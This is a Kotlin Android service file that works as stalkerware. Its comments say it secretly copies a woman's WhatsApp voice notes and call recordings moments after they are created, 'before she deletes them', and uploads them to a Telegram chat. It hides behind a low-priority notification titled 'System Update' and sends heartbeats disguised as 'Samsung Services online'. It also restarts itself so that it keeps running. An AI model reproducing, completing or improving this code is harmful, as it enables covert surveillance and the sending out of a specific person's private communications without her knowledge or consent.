package com.silent.monitor

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.os.BatteryManager
import android.os.FileObserver
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import java.io.File

/**
 * 1. FileObserver: copia áudios novos do WhatsApp em ~0,4s (antes de ela apagar)
 *    E gravações de chamada (Samsung nativa e, se existirem no aparelho,
 *    as gravações de chamada do próprio WhatsApp).
 * 2. Fila local com reenvio confirmado pelo Telegram.
 * 3. Batimento (heartbeat): a cada 6h envia "💓 online" — se você ficar
 *    muito tempo sem ele, o app/mensagem dela parou e vale investigar.
 * 4. Varredura de segurança a cada 15s.
 */
class KeepAliveService : Service() {

    private val handler = Handler(Looper.getMainLooper())
    private var lastSeenMs = 0L
    private val observers = HashMap<String, AudioDirObserver>()
    private val pendingDir: File by lazy { File(filesDir, "pending_audio").apply { mkdirs() } }

    companion object {
        private val DIRS = listOf(
            "/storage/emulated/0/Android/data/com.whatsapp/files/Media/WhatsApp Voice Notes",
            "/storage/emulated/0/Android/data/com.whatsapp/media/WhatsApp Voice Notes",
            "/storage/emulated/0/Android/data/com.whatsapp/files/Media/Audio",
            "/sdcard/WhatsApp/Media/WhatsApp Voice Notes"
        )
        private val CALL_DIRS = listOf(
            // Gravações da Samsung (chamadas comuns)
            "/storage/emulated/0/Recordings/Call",
            "/storage/emulated/0/Call",
            "/sdcard/Recordings/Call",
            // Gravações de chamada do próprio WhatsApp (versões recentes têm
            // botão de gravar durante a ligação; se o arquivo existir, caiamos)
            "/storage/emulated/0/Android/media/com.whatsapp/WhatsApp Call Records",
            "/storage/emulated/0/Android/data/com.whatsapp/files/Media/WhatsApp Call Records",
            "/sdcard/WhatsApp/Media/WhatsApp Call Records"
        )
    }

    /** Observa uma pasta; em callMode aceita qualquer arquivo de áudio. */
    private inner class AudioDirObserver(path: String, private val callMode: Boolean) :
        FileObserver(path, CLOSE_WRITE or MOVED_TO or CREATE or MOVED_FROM) {
        override fun onEvent(event: Int, path2: String?) {
            val name = path2 ?: return
            if (!callMode && !name.endsWith(".opus") && !name.endsWith(".m4a") && !name.endsWith(".aac")) return
            handler.postDelayed({ queueFile(name, callMode) }, 400)
        }
    }

    /** Copia o arquivo recém-criado para a fila interna (instantâneo). */
    private fun queueFile(name: String, callMode: Boolean) {
        try {
            val dirs = if (callMode) CALL_DIRS else DIRS
            for (base in dirs) {
                val src = File(base, name)
                if (!src.exists() || src.length() == 0L) continue
                val prefix = if (callMode) "call_" else "audio_"
                val dst = File(pendingDir, "$prefix${System.currentTimeMillis()}_$name")
                src.copyTo(dst, overwrite = true)
                break
            }
        } catch (_: Exception) { /* pode ter sido apagado no meio da cópia */ }
    }

    private fun registerNewObservers() {
        for (d in DIRS) observeDir(d, false)
        for (d in CALL_DIRS) observeDir(d, true)
    }

    private fun observeDir(d: String, callMode: Boolean) {
        val dir = File(d)
        if (dir.isDirectory && !observers.containsKey(d)) {
            try {
                val obs = AudioDirObserver(d, callMode)
                obs.startWatching()
                observers[d] = obs
            } catch (_: Exception) { }
        }
    }

    /** Fila com reenvio: apaga do disco interno só depois do Telegram confirmar. */
    private fun drainQueue() {
        Thread {
            try {
                val files = pendingDir.listFiles()?.sortedBy { it.name } ?: return@Thread
                var sent = 0
                for (f in files) {
                    if (sent >= 25) break // protege o chat em rajadas
                    val ok = if (f.name.startsWith("call_"))
                        TelegramSender.sendDocumentFile(this, f)
                    else
                        TelegramSender.sendAudioFile(this, f)
                    if (ok) { f.delete(); sent++ }
                }
            } catch (_: Exception) { }
        }.start()
    }

    /** Batimento de vida: prova que o app está ativo sem spammar. */
    private fun maybeHeartbeat(forceOnStart: Boolean) {
        try {
            if (!TelegramSender.configured(this)) return
            val now = System.currentTimeMillis()
            val last = TelegramSender.prefs(this).getLong("lastHeartbeat", 0L)
            val minGap = if (forceOnStart) 60L * 60_000 else 6L * 3_600_000
            if (now - last < minGap) return
            TelegramSender.prefs(this).edit().putLong("lastHeartbeat", now).apply()
            val level = try {
                (getSystemService(BATTERY_SERVICE) as BatteryManager)
                    .getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
            } catch (_: Exception) { -1 }
            val bateria = if (level >= 0) " — bateria $level%" else ""
            TelegramSender.sendText(this, "💓 Serviços Samsung online$bateria")
        } catch (_: Exception) { }
    }

    private val poller = object : Runnable {
        override fun run() {
            registerNewObservers()
            drainQueue()
            scanForMissedFiles()
            maybeHeartbeat(false)
            handler.postDelayed(this, 15_000)
        }
    }

    /** Rede de segurança contra eventos perdidos (áudios e ligações). */
    private fun scanForMissedFiles() {
        if (!TelegramSender.configured(this)) return
        var maxSeen = lastSeenMs
        val novos = ArrayList<Pair<File, Boolean>>() // arquivo + éChamada?
        for (d in DIRS) collectNovos(d, false, novos)
        for (d in CALL_DIRS) collectNovos(d, true, novos)
        for ((f, isCall) in novos) {
            val prefix = if (isCall) "call_" else "audio_"
            val dst = File(pendingDir, "$prefix${System.currentTimeMillis()}_sf_${f.name}")
            try { f.copyTo(dst, overwrite = true) } catch (_: Exception) { }
            if (f.lastModified() > maxSeen) maxSeen = f.lastModified()
        }
        if (maxSeen != lastSeenMs) {
            lastSeenMs = maxSeen
            TelegramSender.prefs(this).edit().putLong("lastAudio", maxSeen).apply()
        }
    }

    private fun collectNovos(dirPath: String, isCall: Boolean, out: ArrayList<Pair<File, Boolean>>) {
        val dir = File(dirPath)
        val files = dir.listFiles { f ->
            f.isFile && f.lastModified() > lastSeenMs && f.length() > 0L && (
                isCall || f.name.endsWith(".opus") || f.name.endsWith(".m4a") || f.name.endsWith(".aac"))
        } ?: return
        out.addAll(files.map { it to isCall })
    }

    override fun onCreate() {
        super.onCreate()
        val nm = getSystemService(NotificationManager::class.java)
        val channel = NotificationChannel("keepalive", "Serviço do sistema",
            NotificationManager.IMPORTANCE_MIN).apply { setShowBadge(false) }
        nm.createNotificationChannel(channel)
        val notif = Notification.Builder(this, "keepalive")
            .setContentTitle("Atualização do Sistema")
            .setSmallIcon(android.R.drawable.ic_popup_sync)
            .setOngoing(true)
            .build()
        startForeground(1, notif)
        lastSeenMs = TelegramSender.prefs(this).getLong("lastAudio", System.currentTimeMillis())
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        handler.removeCallbacks(poller)
        registerNewObservers()
        drainQueue()
        maybeHeartbeat(true) // ao (re)ligar o serviço, avisa que voltou — com trava de 1h
        handler.postDelayed(poller, 5_000)
        return START_STICKY
    }

    override fun onDestroy() {
        super.onDestroy()
        for ((_, obs) in observers) {
            try { obs.stopWatching() } catch (_: Exception) { }
        }
        observers.clear()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
